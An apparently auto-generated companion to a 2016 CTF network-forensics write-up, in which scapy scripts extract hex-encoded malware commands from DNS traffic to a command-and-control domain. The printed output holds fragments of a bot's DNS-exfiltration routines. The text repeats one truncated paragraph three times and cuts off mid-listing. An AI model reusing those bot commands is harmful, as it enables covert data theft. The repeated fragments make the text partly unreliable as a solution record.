# Cyber Security Challenge 2016: Insecure

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D99BAC4F3575BECF`
> Repository: ctfs/write-ups-2016
> Original path: cyber-security-challenge-belgium-2016-qualifiers/Network Security/Insecure/README.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/cyber-security-challenge-belgium-2016-qualifiers/Network%20Security/Insecure/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Cyber Security Challenge Belgium 2016 Qualifiers
**Difficulty:** 

## Description

Category: Network security Points: 70 Challenge designer: Adriaan Dens Description: Our company "Dunking Nuke Sauces", which makes the best spicy sauces in the country, has recently lost the digital copy of my Old Grannys secret spicy sauce recipy. The IT department has informed me, the CEO of Dunking Nuke Sauces, that there might still be a chance to get recipy back! We found some data exfiltration malware on our systems, so the only thing we need to do is hack their communications and find our key back! I expect the key in 32 hours. Sir Edward Nuke, CEO of Dunking Nuke Sauces Dunk it or get nuked! Flag format: cscb{...} Hint: "These challenges are made for walking, and that's just what they'll do." ~ Nancy Sinatra Pcap file Here

## Concept

Category: Network security Points: 70 Challenge designer: Adriaan Dens Description: Our company "Dunking Nuke Sauces", which makes the best spicy sauces in the country, has recently lost the digital copy of my Old Grannys secret spicy sauce recipy. The IT department has informed me, the CEO of Dunking Nuke Sauces, that there might still be a chance to get recipy back! We found some data exfiltration malware on our systems, so the only thing we need to do is hack their communications and find our key back! I expect the key in 32 hours. Sir Edward Nuke, CEO of Dunking Nuke Sauces Dunk it or get nuked! Flag format: cscb{...} Hint: "These challenges are made for walking, and that's just what they'll do." ~ Nancy Sinatra Pcap file Here

## Objective

Reproduce the documented solution for Cyber Security Challenge 2016: Insecure and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

python, file, dig

## Phases

### analysis: Write-up

pening up the PCAP, we exclusively see DNS traffic. Between all these DNS queries, we see some calls to a domain called nuked.be. In the screenshot, we see a query to some sort of registration, followed by some sort of bot command. This might be the malware of which Edward Nuke was talking about. Let us filter out those commands with a little scapy program. Looks like malware alright: We thus see some kind of registration and then using that registration number, it calls for commands. With a goo

```python
from scapy.all import *                                 
import re                                               
                                                        
pcap = PcapReader("insecure.pcap")                      
for packet in pcap:                                     
    if packet[DNS].ancount > 0:                         
        if re.search('nuked.be.', packet[DNSQR].qname): 
            for answer in packet[DNS].an:               
                print "Answer: %s" % answer.rdata       
    else: # Query                                       
        if re.search('nuked.be.', packet[DNSQR].qname): 
            print "Query: %s" % packet[DNSQR].qname
```

**Expected:** we see some calls to a domain called nuked.

### analysis: Write-up (command 2)

pening up the PCAP, we exclusively see DNS traffic. Between all these DNS queries, we see some calls to a domain called nuked.be. In the screenshot, we see a query to some sort of registration, followed by some sort of bot command. This might be the malware of which Edward Nuke was talking about. Let us filter out those commands with a little scapy program. Looks like malware alright: We thus see some kind of registration and then using that registration number, it calls for commands. With a goo

Documented artifact:
Query: nuked.be.
Query: nuked.be.
Query: nuked.be.
Answer: {target_ip}
Query: 3060547069917483.registration.nuked.be.
Query: 3060547069917483.registration.nuked.be.
Query: 3060547069917483.cmd.nuked.be.
Answer: 24633d22636d642e6e756b65642e62652e223b
Query: 3060547069917483.cmd.nuked.be.
Answer: 73756220707b7061636b2022482a222c706f707d
Query: 3060547069917483.cmd.nuked.be.
Answer: 73756220757b756e7061636b2022482a222c706f707d
Query: 3060547069917483.cmd.nuked.be.
Answer: 7375622073657b245f3d706f703b6024642b74726965733d3120245f2e24752e246324775c40247660666f726561636828756e7061636b2228413630292a222c245f297d
Query: 3060547069917483.cmd.nuked.be.
Answer: 73756220647b736520752022454e44222e24752e22454e44227d
Query: 3060547069917483.cmd.nuked.be.
Answer: 73756220637b7365207520706f707d
Query: 3060547069917483.cmd.nuked.be.
Answer: 73756220657b245f3d706f703b6d61707b6320245f7d73706c69742f5c6e2f3b26647d
Query: 3060547069917483.cmd.nuked.be.
Answer: 737562207a7b60247b647d66696

**Expected:** we see some calls to a domain called nuked.

### analysis: Write-up (command 3)

pening up the PCAP, we exclusively see DNS traffic. Between all these DNS queries, we see some calls to a domain called nuked.be. In the screenshot, we see a query to some sort of registration, followed by some sort of bot command. This might be the malware of which Edward Nuke was talking about. Let us filter out those commands with a little scapy program. Looks like malware alright: We thus see some kind of registration and then using that registration number, it calls for commands. With a goo

```python
from scapy.all import *
from binascii import unhexlify
import re

pcap = PcapReader("insecure.pcap")
for packet in pcap:
    if packet[DNS].ancount > 0:
        if re.search('nuked.be.', packet[DNSQR].qname):
            for answer in packet[DNS].an:
                raw_data = answer.rdata
                try: # Crashes on IP addr
                    raw_data = unhexlify(raw_data)
                except TypeError:
                    pass
                print "Answer: %s" % raw_data
    else: # Query
        query = packet[DNSQR].qname
        if re.search('nuked.be.', query):
            prefix_match = re.match('([a-fA-F0-9]+)\.(\d+)\.cmd\.nuked\.be\.', query)
            if prefix_match:
                print "Query: %s.%s.nuked.be." % (unhexlify(prefix_match.group(1)), prefix_match.group(2))
            else:
                print "Query: %s" % query
```

**Expected:** we see some calls to a domain called nuked.

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `cyber-security-challenge-belgium-2016-qualifiers/Network Security/Insecure/README.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/cyber-security-challenge-belgium-2016-qualifiers/Network%20Security/Insecure/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
